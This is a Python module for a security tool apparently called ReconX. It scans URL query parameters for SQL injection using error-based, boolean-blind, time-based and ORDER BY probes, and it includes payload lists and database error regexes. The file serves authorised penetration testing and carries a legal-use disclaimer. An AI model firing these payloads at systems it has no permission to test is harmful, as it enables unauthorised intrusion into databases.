"""
SQL Injection Scanner Module for ReconX.

This module provides automated detection of SQL injection vulnerabilities
in web application URL parameters. It implements four distinct detection
methodologies: error-based, boolean-based blind, time-based blind, and
UNION-based injection techniques.

⚠️  ETHICAL USE DISCLAIMER:
    This tool is intended for authorized security testing and educational
    purposes ONLY. You MUST have explicit, written permission from the
    owner of any system before scanning it. Unauthorized access to computer
    systems is illegal under the Computer Fraud and Abuse Act (CFAA) and
    similar laws worldwide. The authors assume no liability for misuse.
    Always follow responsible disclosure practices.

Detection Methods:
    1. Error-based: Injects payloads that trigger SQL syntax errors and
       checks responses for database-specific error message patterns.
    2. Boolean-based blind: Sends logically true (AND 1=1) vs false
       (AND 1=2) conditions and compares response body lengths to detect
       differential behavior.
    3. Time-based blind: Injects database-specific sleep/delay payloads
       (e.g., SLEEP(), WAITFOR DELAY, pg_sleep()) and measures response
       time to detect injection points.
    4. UNION-based: Uses ORDER BY with incrementing column indices to
       enumerate the number of columns in the underlying query, which
       confirms injectability.

Usage:
    scanner = SQLiScanner(config)
    result = await scanner.run(target="https://example.com", context={})
"""

from __future__ import annotations

import asyncio
import re
import time
from datetime import datetime, timezone
from typing import Any
from urllib.parse import parse_qs, urlencode, urlparse, urlunparse

import aiohttp

from reconx.core.logger import get_module_logger
from reconx.core.models import ModuleResult, SQLiResult
from reconx.modules.base import ReconModule
from reconx.utils.network import fetch_url

# ---------------------------------------------------------------------------
# SQL error patterns — ~25 regexes covering major RDBMS engines
# ---------------------------------------------------------------------------
SQL_ERROR_PATTERNS: list[re.Pattern[str]] = [
    # MySQL
    re.compile(r"You have an error in your SQL syntax", re.IGNORECASE),
    re.compile(r"Warning:.*mysql_", re.IGNORECASE),
    re.compile(r"MySQLSyntaxErrorException", re.IGNORECASE),
    re.compile(r"valid MySQL result", re.IGNORECASE),
    re.compile(r"check the manual that corresponds to your MySQL server version", re.IGNORECASE),
    # PostgreSQL
    re.compile(r"PostgreSQL.*ERROR", re.IGNORECASE),
    re.compile(r"Warning:.*\bpg_", re.IGNORECASE),
    re.compile(r"valid PostgreSQL result", re.IGNORECASE),
    re.compile(r"Npgsql\.", re.IGNORECASE),
    re.compile(r"PG::SyntaxError", re.IGNORECASE),
    # Microsoft SQL Server
    re.compile(r"Driver.*SQL[\-_ ]*Server", re.IGNORECASE),
    re.compile(r"OLE DB.*SQL Server", re.IGNORECASE),
    re.compile(r"\bSQL Server[^&lt;]*Driver", re.IGNORECASE),
    re.compile(r"Warning.*mssql_", re.IGNORECASE),
    re.compile(r"\bUnclosed quotation mark after the character string\b", re.IGNORECASE),
    re.compile(r"Microsoft OLE DB Provider for ODBC Drivers", re.IGNORECASE),
    # Oracle
    re.compile(r"\bORA-\d{4,5}\b", re.IGNORECASE),
    re.compile(r"Oracle error", re.IGNORECASE),
    re.compile(r"Oracle.*Driver", re.IGNORECASE),
    re.compile(r"Warning.*oci_", re.IGNORECASE),
    re.compile(r"quoted string not properly terminated", re.IGNORECASE),
    # SQLite
    re.compile(r"SQLite/JDBCDriver", re.IGNORECASE),
    re.compile(r"SQLite\.Exception", re.IGNORECASE),
    re.compile(r"System\.Data\.SQLite\.SQLiteException", re.IGNORECASE),
    re.compile(r"\[SQLITE_ERROR\]", re.IGNORECASE),
    # Generic / Multi-engine
    re.compile(r"SQL syntax.*near", re.IGNORECASE),
    re.compile(r"Syntax error.*in query expression", re.IGNORECASE),
    re.compile(r"Unclosed quotation mark", re.IGNORECASE),
]

# ---------------------------------------------------------------------------
# Injection payloads grouped by detection technique
# ---------------------------------------------------------------------------
SQLI_PAYLOADS: dict[str, list[str]] = {
    "error": [
        "'",
        "\"",
        "' OR '1'='1",
        "\" OR \"1\"=\"1",
        "' OR ''='",
        "1' AND '1'='1",
        "1 AND 1=CONVERT(int,@@version)--",
        "' UNION SELECT NULL--",
        "1;SELECT 1--",
        "') OR ('1'='1",
    ],
    "boolean": [
        "' AND 1=1--",
        "' AND 1=2--",
        "\" AND 1=1--",
        "\" AND 1=2--",
        " AND 1=1--",
        " AND 1=2--",
        "' AND 'a'='a",
        "' AND 'a'='b",
        ") AND (1=1",
        ") AND (1=2",
    ],
    "time": [
        "' OR SLEEP(5)--",
        "\" OR SLEEP(5)--",
        " OR SLEEP(5)--",
        "'; WAITFOR DELAY '0:0:5'--",
        "\"; WAITFOR DELAY '0:0:5'--",
        " ; WAITFOR DELAY '0:0:5'--",
        "' OR pg_sleep(5)--",
        "\" OR pg_sleep(5)--",
        "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
        "1) OR SLEEP(5)#",
    ],
    "union": [
        "' ORDER BY 1--",
        "' ORDER BY 2--",
        "' ORDER BY 3--",
        "' ORDER BY 5--",
        "' ORDER BY 10--",
        "' ORDER BY 15--",
        "' ORDER BY 20--",
        "' ORDER BY 25--",
        "' ORDER BY 50--",
        "' ORDER BY 100--",
    ],
}

# Threshold (seconds) for time-based detection
_TIME_THRESHOLD: float = 4.0
# Percentage difference threshold for boolean-based detection
_BOOLEAN_LENGTH_DIFF_RATIO: float = 0.05


class SQLiScanner(ReconModule):
    """SQL injection vulnerability scanner.

    Scans URL parameters of discovered endpoints for SQL injection
    vulnerabilities using error-based, boolean-based blind, time-based blind,
    and UNION-based detection techniques.

    Attributes:
        name: Module identifier string.
        description: Human-readable module description.
    """

    name: str = "sqli"
    description: str = "SQL injection vulnerability scanner"

    def __init__(self, config: Any) -> None:
        """Initialise the SQLi scanner.

        Args:
            config: A ``ScanConfig`` instance providing ``threads`` (int)
                for concurrency and ``timeout`` (float) for HTTP request
                timeouts.
        """
        super().__init__(config)
        self.logger = get_module_logger(self.name)
        self._semaphore: asyncio.Semaphore = asyncio.Semaphore(
            getattr(self.config, "threads", 10)
        )
        self._timeout: float = float(getattr(self.config, "timeout", 10.0))

    # ------------------------------------------------------------------
    # Public API
    # ------------------------------------------------------------------

    async def run(
        self,
        target: str,
        context: dict[str, Any],
    ) -> ModuleResult:
        """Execute the SQL injection scan against the target.

        Builds a list of candidate URLs (from the raw target and any URLs
        previously discovered by the ``dirbrute`` module), tests each
        parameterised URL for SQL injection, and stores results under
        ``context['sqli']``.

        Args:
            target: The base target URL (e.g. ``https://example.com``).
            context: Shared context dict populated by prior modules.  The
                scanner reads ``context.get('dirbrute', [])`` for additional
                discovered URLs.

        Returns:
            A ``ModuleResult`` summarising findings from the scan.
        """
        start: datetime = datetime.now(timezone.utc)
        results: list[SQLiResult] = []
        status: str = "completed"
        error: str | None = None

        try:
            self.logger.info("Starting SQL injection scan on %s", target)

            # 1. Collect target URLs
            urls: list[str] = self._build_target_urls(target, context)
            self.logger.info("Collected %d candidate URL(s) for testing", len(urls))

            # 2. Filter to only URLs that have query parameters
            parameterised_urls: list[str] = [
                u for u in urls if urlparse(u).query
            ]
            self.logger.info(
                "%d URL(s) have query parameters", len(parameterised_urls)
            )

            if not parameterised_urls:
                self.logger.warning(
                    "No parameterised URLs found — skipping SQLi tests"
                )
            else:
                # 3. Launch concurrent scan tasks
                tasks: list[asyncio.Task[list[SQLiResult]]] = [
                    asyncio.create_task(self._test_url(url))
                    for url in parameterised_urls
                ]
                nested_results: list[list[SQLiResult]] = await asyncio.gather(
                    *tasks, return_exceptions=False
                )
                for batch in nested_results:
                    results.extend(batch)

            # 4. Store results in shared context
            context["sqli"] = results
            self.logger.info(
                "SQL injection scan complete — %d finding(s)", len(results)
            )

        except Exception as exc:
            self.logger.error("SQL injection scan failed: %s", exc, exc_info=True)
            status = "error"
            error = str(exc)

        end: datetime = datetime.now(timezone.utc)
        return ModuleResult(
            module_name=self.name,
            results=results,
            start_time=start,
            end_time=end,
            status=status,
            error=error,
            result_count=len(results),
        )

    # ------------------------------------------------------------------
    # URL collection helpers
    # ------------------------------------------------------------------

    def _build_target_urls(
        self,
        target: str,
        context: dict[str, Any],
    ) -> list[str]:
        """Aggregate target URLs from the base target and dirbrute results.

        Args:
            target: The primary scan target URL.
            context: Shared module context that may contain a ``dirbrute``
                key with previously discovered URLs or result objects.

        Returns:
            A deduplicated list of URLs to test.
        """
        urls: set[str] = set()

        # Always include the primary target
        if target:
            urls.add(target.rstrip("/"))

        # Pull in URLs from directory brute-force results
        dirbrute_results: list[Any] = context.get("dirbrute", [])
        for entry in dirbrute_results:
            url: str | None = None
            if isinstance(entry, str):
                url = entry
            elif hasattr(entry, "url"):
                url = entry.url  # type: ignore[union-attr]
            elif isinstance(entry, dict) and "url" in entry:
                url = entry["url"]
            if url:
                urls.add(url.rstrip("/"))

        return list(urls)

    # ------------------------------------------------------------------
    # Per-URL testing
    # ------------------------------------------------------------------

    async def _test_url(self, url: str) -> list[SQLiResult]:
        """Test every query parameter in *url* for SQL injection.

        Each parameter is tested independently — the remaining parameters
        keep their original values so that the application still processes
        the request normally.

        Args:
            url: A fully-qualified URL with at least one query parameter.

        Returns:
            A list of ``SQLiResult`` objects for any confirmed findings.
        """
        findings: list[SQLiResult] = []
        parsed = urlparse(url)
        params: dict[str, list[str]] = parse_qs(parsed.query, keep_blank_values=True)

        for param_name in params:
            self.logger.debug("Testing parameter '%s' on %s", param_name, url)
            for injection_type, payloads in SQLI_PAYLOADS.items():
                result = await self._test_parameter(
                    url, parsed, params, param_name, injection_type, payloads
                )
                if result is not None:
                    findings.append(result)
                    # Once we detect one injection type per param, move on
                    self.logger.info(
                        "SQLi confirmed: %s | param=%s | type=%s",
                        url,
                        param_name,
                        injection_type,
                    )
                    break  # next parameter

        return findings

    async def _test_parameter(
        self,
        original_url: str,
        parsed: Any,
        params: dict[str, list[str]],
        param_name: str,
        injection_type: str,
        payloads: list[str],
    ) -> SQLiResult | None:
        """Dispatch to the correct detection handler for *injection_type*.

        Args:
            original_url: The unmodified URL being tested.
            parsed: ``urlparse`` result for *original_url*.
            params: Parsed query parameters (``parse_qs`` output).
            param_name: The specific parameter under test.
            injection_type: One of ``'error'``, ``'boolean'``, ``'time'``,
                or ``'union'``.
            payloads: The payload list for this injection type.

        Returns:
            A ``SQLiResult`` if the parameter is vulnerable, else ``None``.
        """
        handler_map = {
            "error": self._test_error_based,
            "boolean": self._test_boolean_based,
            "time": self._test_time_based,
            "union": self._test_union_based,
        }
        handler = handler_map.get(injection_type)
        if handler is None:
            self.logger.warning("Unknown injection type: %s", injection_type)
            return None

        return await handler(original_url, parsed, params, param_name, payloads)

    # ------------------------------------------------------------------
    # Detection method implementations
    # ------------------------------------------------------------------

    async def _test_error_based(
        self,
        original_url: str,
        parsed: Any,
        params: dict[str, list[str]],
        param_name: str,
        payloads: list[str],
    ) -> SQLiResult | None:
        """Error-based detection.

        Injects each payload and scans the response body for known SQL
        error message patterns that indicate the input reached the query
        layer unsanitised.

        Returns:
            ``SQLiResult`` on first match, else ``None``.
        """
        for payload in payloads:
            test_url = self._inject_payload(parsed, params, param_name, payload)
            async with self._semaphore:
                status_code, body, _ = await self._fetch(test_url)

            if status_code == 0:
                continue

            for pattern in SQL_ERROR_PATTERNS:
                match = pattern.search(body)
                if match:
                    return SQLiResult(
                        url=original_url,
                        parameter=param_name,
                        method="GET",
                        payload=payload,
                        evidence=match.group(0)[:200],
                        injection_type="error-based",
                        severity="high",
                    )
        return None

    async def _test_boolean_based(
        self,
        original_url: str,
        parsed: Any,
        params: dict[str, list[str]],
        param_name: str,
        payloads: list[str],
    ) -> SQLiResult | None:
        """Boolean-based blind detection.

        Sends paired true/false payloads (e.g. ``AND 1=1`` vs ``AND 1=2``)
        and compares response body lengths.  A significant length
        discrepancy (> ``_BOOLEAN_LENGTH_DIFF_RATIO``) suggests the
        injected condition reached the SQL query.

        Returns:
            ``SQLiResult`` if differential behaviour is detected, else ``None``.
        """
        # Payloads alternate: true @ even index, false @ odd index
        for i in range(0, len(payloads) - 1, 2):
            true_payload = payloads[i]
            false_payload = payloads[i + 1]

            true_url = self._inject_payload(parsed, params, param_name, true_payload)
            false_url = self._inject_payload(parsed, params, param_name, false_payload)

            async with self._semaphore:
                true_status, true_body, _ = await self._fetch(true_url)
            async with self._semaphore:
                false_status, false_body, _ = await self._fetch(false_url)

            if true_status == 0 or false_status == 0:
                continue

            true_len = len(true_body)
            false_len = len(false_body)
            max_len = max(true_len, false_len, 1)

            diff_ratio = abs(true_len - false_len) / max_len
            if diff_ratio > _BOOLEAN_LENGTH_DIFF_RATIO and true_len != false_len:
                evidence = (
                    f"Boolean differential: true_len={true_len}, "
                    f"false_len={false_len}, diff_ratio={diff_ratio:.4f}"
                )
                return SQLiResult(
                    url=original_url,
                    parameter=param_name,
                    method="GET",
                    payload=true_payload,
                    evidence=evidence,
                    injection_type="boolean-based blind",
                    severity="high",
                )
        return None

    async def _test_time_based(
        self,
        original_url: str,
        parsed: Any,
        params: dict[str, list[str]],
        param_name: str,
        payloads: list[str],
    ) -> SQLiResult | None:
        """Time-based blind detection.

        Injects SLEEP / WAITFOR / pg_sleep payloads and measures actual
        response time.  If the response takes longer than
        ``_TIME_THRESHOLD`` seconds, it suggests the delay function
        executed on the server.

        Returns:
            ``SQLiResult`` if a delay is observed, else ``None``.
        """
        for payload in payloads:
            test_url = self._inject_payload(parsed, params, param_name, payload)

            start = time.monotonic()
            async with self._semaphore:
                status_code, _, _ = await self._fetch(test_url)
            elapsed = time.monotonic() - start

            if status_code == 0:
                continue

            if elapsed >= _TIME_THRESHOLD:
                evidence = (
                    f"Response delayed {elapsed:.2f}s "
                    f"(threshold: {_TIME_THRESHOLD}s)"
                )
                return SQLiResult(
                    url=original_url,
                    parameter=param_name,
                    method="GET",
                    payload=payload,
                    evidence=evidence,
                    injection_type="time-based blind",
                    severity="medium",
                )
        return None

    async def _test_union_based(
        self,
        original_url: str,
        parsed: Any,
        params: dict[str, list[str]],
        param_name: str,
        payloads: list[str],
    ) -> SQLiResult | None:
        """UNION-based detection via ORDER BY enumeration.

        Tests ``ORDER BY <N>`` with increasing column indices.  When the
        server returns a normal response for ``ORDER BY N`` but an error
        for ``ORDER BY N+1``, the query's column count is N — confirming
        the parameter is injectable.

        Returns:
            ``SQLiResult`` when a column-count boundary is found, else ``None``.
        """
        last_success_payload: str | None = None

        for payload in payloads:
            test_url = self._inject_payload(parsed, params, param_name, payload)

            async with self._semaphore:
                status_code, body, _ = await self._fetch(test_url)

            if status_code == 0:
                continue

            # Check if ORDER BY caused a SQL error (column count exceeded)
            has_error = any(p.search(body) for p in SQL_ERROR_PATTERNS)

            if has_error and last_success_payload is not None:
                # Previous ORDER BY succeeded; this one failed → boundary found
                evidence = (
                    f"ORDER BY boundary detected: '{last_success_payload}' "
                    f"succeeded but '{payload}' caused SQL error"
                )
                return SQLiResult(
                    url=original_url,
                    parameter=param_name,
                    method="GET",
                    payload=last_success_payload,
                    evidence=evidence,
                    injection_type="union-based",
                    severity="high",
                )

            if not has_error:
                last_success_payload = payload

        return None

    # ------------------------------------------------------------------
    # Utility methods
    # ------------------------------------------------------------------

    def _inject_payload(
        self,
        parsed: Any,
        params: dict[str, list[str]],
        param_name: str,
        payload: str,
    ) -> str:
        """Build a URL with *payload* injected into *param_name*.

        All other parameters retain their original values so that the
        request remains valid from the application's perspective.

        Args:
            parsed: ``urlparse`` result object.
            params: Original parsed query parameters.
            param_name: Name of the parameter to inject into.
            payload: The injection payload string.

        Returns:
            A fully-qualified URL string with the payload injected.
        """
        modified: dict[str, str] = {}
        for key, values in params.items():
            if key == param_name:
                original_value = values[0] if values else ""
                modified[key] = original_value + payload
            else:
                modified[key] = values[0] if values else ""

        new_query = urlencode(modified)
        injected_url = urlunparse((
            parsed.scheme,
            parsed.netloc,
            parsed.path,
            parsed.params,
            new_query,
            parsed.fragment,
        ))
        return injected_url

    async def _fetch(self, url: str) -> tuple[int, str, dict[str, str]]:
        """Fetch a URL with error handling.

        Wraps ``fetch_url`` and falls back to ``aiohttp`` if needed.
        Returns ``(0, '', {})`` on any transport-level failure.

        Args:
            url: The URL to retrieve.

        Returns:
            A tuple of ``(status_code, body, headers)``.  Returns
            ``(0, '', {})`` on error.
        """
        try:
            status_code, body, headers = await asyncio.wait_for(
                self._do_fetch(url),
                timeout=self._timeout + 10,  # extra buffer beyond server sleep
            )
            return status_code, body, headers
        except asyncio.TimeoutError:
            self.logger.debug("Request timed out: %s", url)
            return 0, "", {}
        except Exception as exc:
            self.logger.debug("Fetch error for %s: %s", url, exc)
            return 0, "", {}

    async def _do_fetch(self, url: str) -> tuple[int, str, dict[str, str]]:
        """Perform the actual HTTP request.

        Attempts to use the project's ``fetch_url`` utility first.  If it
        returns a zero status code (indicating failure), falls back to a
        direct ``aiohttp`` request.

        Args:
            url: Target URL.

        Returns:
            ``(status_code, body, headers)`` tuple.
        """
        # Try the project's shared fetch utility first
        try:
            status_code, body, headers = fetch_url(url)
            if status_code != 0:
                return status_code, body, headers
        except TypeError:
            # fetch_url might be async in some configurations
            result = await fetch_url(url)  # type: ignore[misc]
            if isinstance(result, tuple) and len(result) == 3:
                status_code, body, headers = result
                if status_code != 0:
                    return status_code, body, headers
        except Exception:
            pass  # fall through to aiohttp

        # Fallback: direct aiohttp request
        try:
            timeout = aiohttp.ClientTimeout(total=self._timeout + 8)
            async with aiohttp.ClientSession(timeout=timeout) as session:
                async with session.get(
                    url,
                    ssl=False,
                    allow_redirects=True,
                ) as resp:
                    body_text = await resp.text(errors="replace")
                    resp_headers = {k: v for k, v in resp.headers.items()}
                    return resp.status, body_text, resp_headers
        except Exception as exc:
            self.logger.debug("aiohttp fallback failed for %s: %s", url, exc)
            return 0, "", {}
